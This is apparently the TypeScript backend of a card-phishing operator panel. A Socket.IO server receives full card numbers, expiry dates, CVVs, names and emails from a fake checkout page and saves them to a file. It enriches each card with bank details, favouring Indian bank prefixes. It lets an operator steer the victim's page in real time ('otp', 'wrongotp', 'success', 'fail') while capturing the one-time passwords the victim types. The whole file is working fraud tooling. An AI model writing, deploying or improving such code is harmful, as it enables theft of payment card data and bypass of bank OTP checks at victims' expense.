/**
 * Admin WebSocket Service — receives card data from checkout, forwards to admin.
 *
 * Features:
 * - File-based persistence (/data/entries.json)
 * - Multi-source BIN lookup (binlist.net + bincheck.io + fallback)
 * - OTP command support (otp / wrongotp / success / fail)
 * - Resend OTP notification
 * - OTP value display in admin panel
 */

import { createServer, IncomingMessage, ServerResponse } from 'http';
import { Server } from 'socket.io';
import { readFileSync, writeFileSync, existsSync, mkdirSync } from 'fs';
import { join } from 'path';

const PORT = process.env.PORT ? parseInt(process.env.PORT) : 3003;
const DATA_DIR = '/data';
const ENTRIES_FILE = join(DATA_DIR, 'entries.json');

interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status: 'pending' | 'approved' | 'rejected' | 'otp';
  binInfo?: { bank?: string; scheme?: string; country?: string };
  otpValue?: string;
  logs?: { message: string; timestamp: number }[];
}

const entries: CardData[] = [];
const sessions = new Map<string, string>();

function loadEntries() {
  try {
    if (existsSync(ENTRIES_FILE)) {
      const raw = readFileSync(ENTRIES_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (Array.isArray(data)) {
        entries.push(...data);
        console.log(`[Admin WS] Loaded ${entries.length} entries from file`);
      }
    }
  } catch (e) { console.log('[Admin WS] Error loading entries:', e); }
}

let saveTimer: ReturnType<typeof setTimeout> | null = null;
function saveEntries() {
  if (saveTimer) clearTimeout(saveTimer);
  saveTimer = setTimeout(() => {
    try {
      if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
      writeFileSync(ENTRIES_FILE, JSON.stringify(entries));
      console.log(`[Admin WS] Saved ${entries.length} entries to file`);
    } catch (e) { console.log('[Admin WS] Error saving:', e); }
  }, 500);
}

loadEntries();

// ── Multi-source BIN lookup ──────────────────────────────────────────────
async function lookupBin(cardNumber: string): Promise<{ bank?: string; scheme?: string; country?: string }> {
  const bin = cardNumber.replace(/\D/g, '').slice(0, 6);
  if (bin.length < 6) return {};

  // Source 1: binlist.net
  try {
    const res = await fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } });
    if (res.ok) {
      const data = await res.json();
      if (data.bank?.name) {
        return { bank: data.bank.name, scheme: data.scheme, country: data.country?.name };
      }
    }
  } catch {}

  // Source 2: bincheck.io (via their API)
  try {
    const res = await fetch(`https://api.bincheck.io/v1/${bin}`);
    if (res.ok) {
      const data = await res.json();
      if (data.bank) {
        return { bank: data.bank, scheme: data.brand || data.scheme, country: data.country };
      }
    }
  } catch {}

  // Source 3: bintable.com fallback (scrape-free API)
  try {
    const res = await fetch(`https://api.bintable.com/v1/${bin}`);
    if (res.ok) {
      const data = await res.json();
      if (data?.data?.bank) {
        return { bank: data.data.bank, scheme: data.data.brand, country: data.data.country };
      }
    }
  } catch {}

  // Fallback: derive bank name from card number prefix (common Indian banks)
  const bankPrefixes: Record<string, string> = {
    '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
    '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
    '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
    '5288': 'ICICI Bank', '4376': 'ICICI Bank',
    '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
    '5249': 'Axis Bank', '4118': 'Axis Bank',
    '4178': 'State Bank of India', '4576': 'State Bank of India',
    '5264': 'State Bank of India', '5244': 'State Bank of India',
    '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
    '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
    '4386': 'American Express', '3742': 'American Express',
    '3795': 'American Express',
  };
  const prefix4 = bin.slice(0, 4);
  if (bankPrefixes[prefix4]) {
    return { bank: bankPrefixes[prefix4] };
  }

  return { bank: 'Unknown Bank' };
}

// ── HTTP server ──────────────────────────────────────────────────────────
const httpServer = createServer(async (req: IncomingMessage, res: ServerResponse) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') { res.writeHead(204); res.end(); return; }

  // Health check
  if (req.method === 'GET' && (req.url === '/' || req.url === '/health')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok', entries: entries.length, clients: io.engine.clientsCount }));
    return;
  }

  // BIN lookup endpoint: GET /bin/:bin
  if (req.method === 'GET' && req.url?.startsWith('/bin/')) {
    const bin = req.url.replace('/bin/', '');
    try {
      const r = await fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } });
      if (r.ok) {
        const data = await r.json();
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ bank: data.bank?.name || '', scheme: data.scheme, country: data.country?.name }));
        return;
      }
    } catch {}
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ bank: '', scheme: '' }));
    return;
  }

  res.writeHead(404); res.end('Not found');
});

const io = new Server(httpServer, {
  cors: { origin: '*', methods: ['GET', 'POST'] },
  pingTimeout: 120000, pingInterval: 25000, connectTimeout: 20000, allowEIO3: true,
});

io.on('connection', (socket) => {
  console.log(`[Admin WS] Client connected: ${socket.id}`);
  socket.emit('entries-history', entries);

  socket.on('register-checkout', (sessionId: string) => {
    sessions.set(sessionId, socket.id);
    console.log(`[Admin WS] Checkout registered: ${sessionId}`);
  });

  socket.on('card-data', async (data: Omit<CardData, 'status'>) => {
    const entry: CardData = { ...data, status: 'pending', logs: [] };
    if (!entries.some((e) => e.sessionId === entry.sessionId)) {
      entries.unshift(entry);
      saveEntries();
      // BIN lookup (non-blocking)
      lookupBin(data.cardNumber).then((binInfo) => {
        const idx = entries.findIndex((e) => e.sessionId === entry.sessionId);
        if (idx !== -1) {
          entries[idx].binInfo = binInfo;
          io.emit('entry-update', { sessionId: entry.sessionId, binInfo });
          saveEntries();
        }
      });
    }
    io.emit('card-data', entry);
    console.log(`[Admin WS] Card data: ${entry.email} (total: ${entries.length})`);
  });

  // Payment decision: otp / wrongotp / success / fail
  socket.on('payment-decision', (data: { action: 'success' | 'fail' | 'otp' | 'wrongotp'; sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry && data.action !== 'wrongotp') {
      entry.status = data.action === 'success' ? 'approved' : data.action === 'fail' ? 'rejected' : 'otp';
      saveEntries();
    }
    io.emit('entry-update', { sessionId: data.sessionId, status: entry?.status, action: data.action });

    const checkoutSocketId = sessions.get(data.sessionId);
    if (checkoutSocketId) {
      io.to(checkoutSocketId).emit('payment-decision', { action: data.action, sessionId: data.sessionId });
      console.log(`[Admin WS] Decision: ${data.action} → ${data.sessionId}`);
    }
  });

  // User submitted OTP → update entry + broadcast to admin
  socket.on('otp-submit', (data: { sessionId: string; otp: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      entry.otpValue = data.otp;
      if (!entry.logs) entry.logs = [];
      entry.logs.unshift({ message: `User submitted OTP: ${data.otp}`, timestamp: Date.now() });
      saveEntries();
      io.emit('entry-update', { sessionId: data.sessionId, otpValue: data.otp, logs: entry.logs });
      console.log(`[Admin WS] OTP submitted: ${data.otp} for ${data.sessionId}`);
    }
  });

  // User clicked Resend OTP → notify admin
  socket.on('resend-otp', (data: { sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      if (!entry.logs) entry.logs = [];
      entry.logs.unshift({ message: 'User clicked Resend OTP', timestamp: Date.now() });
      saveEntries();
      io.emit('entry-update', { sessionId: data.sessionId, logs: entry.logs });
      console.log(`[Admin WS] Resend OTP requested for ${data.sessionId}`);
    }
  });

  socket.on('entry-delete', (data: { sessionId: string }) => {
    const idx = entries.findIndex((e) => e.sessionId === data.sessionId);
    if (idx !== -1) {
      entries.splice(idx, 1);
      saveEntries();
      io.emit('entry-deleted', { sessionId: data.sessionId });
      console.log(`[Admin WS] Entry deleted: ${data.sessionId}`);
    }
  });

  socket.on('disconnect', (reason) => {
    for (const [sessionId, socketId] of sessions.entries()) {
      if (socketId === socket.id) { sessions.delete(sessionId); break; }
    }
    console.log(`[Admin WS] Client disconnected: ${socket.id} (${reason})`);
  });
});

httpServer.listen(PORT, () => console.log(`[Admin WS] Server on port ${PORT}, ${entries.length} entries loaded`));
